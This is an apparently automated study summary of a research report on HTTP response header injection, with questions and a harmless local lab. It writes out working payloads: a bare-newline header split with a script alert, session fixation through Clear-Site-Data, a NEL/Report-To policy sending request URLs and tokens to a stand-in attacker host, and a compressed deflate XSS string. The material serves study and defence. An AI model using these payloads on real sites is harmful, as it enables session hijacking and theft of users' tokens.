> **Automated Critic Score:** `10/10` (Verified Single-Source + Tavily Open-Web)

# Teardown: What damage can you do with response header injection?

* **Primary Source Anchor:** What damage can you do with response header injection? — Gareth Heyes (December 17, 2026) — [Primary Report](https://portswigger.net/research/response-header-injection)
* **Zero-Assumptions Context:** Web servers and applications are built to dynamically construct HTTP responses—including headers and body text—based on user input. Under normal operations, an application safely reflects parameters into the response body or sets headers (like `Set-Cookie` or `Content-Type`) using strict sanitization. Organizations run these architectures to deliver personalized web applications via standard HTTP/1.1 or HTTP/2 protocols, assuming headers and bodies remain structurally isolated and securely bounded.
* **30-Second Prerequisite Check:** 
  * **CRLF Injection / Header Injection:** A vulnerability where an attacker injects Carriage Return (`\r`, ASCII 0x0D) and Line Feed (`\n`, ASCII 0x0A) characters into an application-controlled HTTP response header, allowing them to manipulate subsequent headers or inject an arbitrary response body.
  * **HTTP Compression (Gzip/Brotli/Deflate):** Algorithms used by web servers to compress response bodies to save bandwidth; the browser automatically decompresses these streams before parsing them as HTML or JavaScript.

---

## 1. How the Researcher Found It (The Messy Middle)
* **Seed clue:** The author started with a narrow question: if all an attacker has is control over a single response header, what can the browser's native features, caching mechanisms, and decoders do for them? Inspired by work from Tom Stacey and Tobia Righi on CRLF-powered desync attacks, the author investigated browser source code (Chrome, Firefox, Safari) to uncover headers that execute powerful client-side side-effects.
* **Dead ends & gotchas:** Many traditional header injections are blocked because applications or WAFs filter out carriage return (`\r`) characters, or because HTTP/2 and HTTP/3 protocols strictly reject raw newline characters in header values. Furthermore, standard HTML escaping (`htmlspecialchars`) blocks classic `<script>` injection vectors, and strict Content-Type enforcement limits how browsers treat payloads.
* **Breakthrough pivot:** The author discovered that Firefox splits header lines on a bare newline (`\n`) without requiring a preceding carriage return (`\r`), bypassing basic CRLF filters. Additionally, by leveraging HTTP compression (`Content-Encoding: deflate` or `br`), an attacker can supply a compressed byte stream where character-by-character HTML escaping transforms into valid, unescaped executable code upon browser decompression.

---

## 2. Line-by-Line Wire-Level Dissection (Strictly From This Report)

### Snippet 1: Firefox Bare Newline Header Split
```http
%0aContent-Type:%20text/html%0a%0a<script>alert(document.domain)</script>
```
* **Under the hood:** `%0a` is the URL-encoded representation of a bare Line Feed (`\n`, ASCII 0x0A). Firefox's network stack (`netwerk/protocol/http/nsHttpTransaction.cpp`) parses header lines separated purely by `\n` (without needing `\r`). This introduces a new `Content-Type: text/html` header, creates an empty line signaling the end of the HTTP headers, and injects an arbitrary HTML body containing a JavaScript alert payload. This bypasses filters looking strictly for the traditional `\r\n` sequence, though it is restricted to HTTP/1.1 because HTTP/2 and HTTP/3 reject newlines in header values.
* **Trust boundary broken:** Assumes that header delimiters always conform strictly to the standard CRLF (`\r\n`) protocol specification and that input validation filters catch all newline variants.

### Snippet 2: Session Fixation via Clear-Site-Data
```http
HTTP/1.1 302 Found
Location: /home
Clear-Site-Data: "cookies", "storage"
Set-Cookie: session=ATTACKER_PRELOGIN_ID; Path=/; Secure; HttpOnly; SameSite=Lax
```
* **Under the hood:** The `Clear-Site-Data` header instructs the browser to wipe specified client-side state domains (`"cookies"` and `"storage"`). Immediately following this, the injected `Set-Cookie` header establishes an attacker-controlled pre-login session token (`ATTACKER_PRELOGIN_ID`). When the victim interacts with the application, their existing identity is wiped, and they are forced into the attacker's pre-configured session (or login CSRF state). Safari honors this over HTTPS when values are quoted (`WebCore/platform/network/HTTPParsers.cpp`).
* **Trust boundary broken:** Assumes session tokens and local storage state are immune to external orchestration via response headers, and that existing secure authentication states cannot be forcibly purged and replaced mid-navigation.

### Snippet 3: Persistent Request Logging via NEL (Network Error Logging)
```http
Report-To: {"group":"collect","max_age":2147483647,"endpoints":[{"url":"https://collector.attacker.example/nel"}]}
NEL: {"report_to":"collect","max_age":2147483647,"include_subdomains":false,"success_fraction":1.0,"failure_fraction":1.0}
```
* **Under the hood:** Network Error Logging (NEL) and `Report-To` establish a persistent browser policy. Setting `max_age` to `2147483647` (the maximum signed 32-bit integer supported by Chrome, roughly 68 years) stores this policy across browser restarts. Setting `success_fraction: 1.0` forces the browser to silently POST a JSON body containing every successful HTTP request URL (including query parameters, access tokens, and reset tokens) to the attacker's collection endpoint without requiring the header to be present on subsequent requests.
* **Trust boundary broken:** Assumes that reporting mechanisms designed for server diagnostics are temporary, ephemeral, and cannot be co-opted into a multi-decade persistent exfiltration engine.

### Snippet 4: Compressed Deflate XSS Payload
```text
L-Xp%60A~%5EI~zzNj~%5EjQQ~QJjIbfNq~%5EN~bJqrQfAIbNjQI~Aj%5ER~JeqYzfnzqQ2P%1EH%23d%11r6%40%05%0A%40%15%0AP%23m%13A%06h%18j%2A%2CX%60%07
```
* **Under the hood:** The server wraps a reflection inside escaped JSON: `{"data":"<?=htmlspecialchars($_GET['x'])?>"}` accompanied by `Content-Encoding: deflate`. Because `{"` is not a zlib header, Chrome falls back to raw deflate, interpreting the server's own prefix bytes as part of the compressed stream. The attacker crafts an input string that passes completely through `htmlspecialchars` (surviving HTML encoding) but acts as valid Huffman-encoded compressed bits that complete the stream and decode into an unescaped payload like `<img src onerror=alert(1)>`. The browser decompresses the byte stream *before* rendering, turning HTML-escaped text into active DOM execution.
* **Trust boundary broken:** Assumes that output encoding (`htmlspecialchars`) executed prior to transport is sufficient to prevent script execution, ignoring the fact that client-side decompression engines process and decode raw byte streams after encoding has occurred.

---

## 3. Cross-Platform Bridge
* **macOS Mapping:** In macOS application sandboxing and WebKit-based desktop clients (such as Electron apps or native Safari web views), improper handling of HTTP response headers can allow rogue upstream proxies or manipulated local responses to pollute local storage, cookies, and process-level credential caches.
* **AWS / Cloud / SaaS Mapping:** In cloud architectures utilizing API gateways, CloudFront distributions, or Application Load Balancers (ALBs), improper upstream backend responses containing injected headers can poison edge caches (via mechanisms like `No-Vary-Search`) or leak sensitive multi-tenant query parameters and tokens to third-party endpoints via reporting headers (`NEL` / `Reporting-Endpoints`).

---

## 4. Safe Personal-Mac Lab (5-10 Min)
* **Run locally:** 
Run a simple Python HTTP server to inspect how Python handles basic raw header strings and response formatting locally:
```bash
python3 -m http.server 8080 --bind 127.0.0.1
```
* **What to look for:** 
Open a separate terminal window and send a test curl request to verify local HTTP response header handling:
```bash
curl -i http://127.0.0.1:8080/
```
Observe the standard headers (`Content-Type`, `Server`, `Date`) returned by the local Python server socket.
* **1-line cleanup:** 
```bash
kill $(pgrep -f "python3 -m http.server 8080")
```

---

## 5. Blind Recall Check
* **60-Second Look Back:** Recall from your previous technical reviews how protocol parsers handle malformed inputs and why strict boundary validation between transport headers and application bodies is mandatory.
* **Today's 2 Questions:** 
  1. Why does Firefox successfully process a header injection utilizing a bare newline (`\n`) while modern HTTP/2 and HTTP/3 protocol implementations reject it outright?
     <details><summary>Reveal Answer</summary>Firefox's HTTP transaction implementation (<code>netwerk/protocol/http/nsHttpTransaction.cpp</code>) splits header lines on a bare <code>\n</code> without requiring a preceding carriage return (<code>\r</code>) over HTTP/1.1. HTTP/2 and HTTP/3 enforce binary framing and strict protocol rules at the wire level that explicitly prohibit raw newline characters within header field values.</details>
  2. How does combining `Content-Encoding: deflate` with HTML-escaped server output bypass standard escaping functions like <code>htmlspecialchars</code> to achieve XSS?
     <details><summary>Reveal Answer</summary>The browser decompresses the HTTP response body *after* receiving and unescaping the transport-level encoding. By crafting an input string that survives <code>htmlspecialchars</code> as ASCII bytes but functions as valid Huffman-encoded compressed data continuing the server's raw deflate stream, the browser decompresses the payload into unescaped executable HTML/JavaScript tags (such as <code>&lt;img src onerror=...&gt;</code>) right before rendering.</details>

---

## 6. Supplemental External Explainers (Tavily Open-Web)
* **Broader Industry Context on Injection Mechanics:** For an overview of how failure to validate user input across server response headers leads to downstream risks like cookie tampering and redirection abuse, refer to the [ITU Online Guide on HTTP Header Injection](https://www.ituonline.com/tech-definitions/what-is-a-header-injection-attack).
* **Security Risk Analysis:** For a concise summary of how unvalidated input processed into HTTP response headers impacts modern browsers, proxies, and application caches, consult the [Startup Defense Guide on HTTP Header Injection](https://www.startupdefense.io/cyberattacks/http-header-injection).
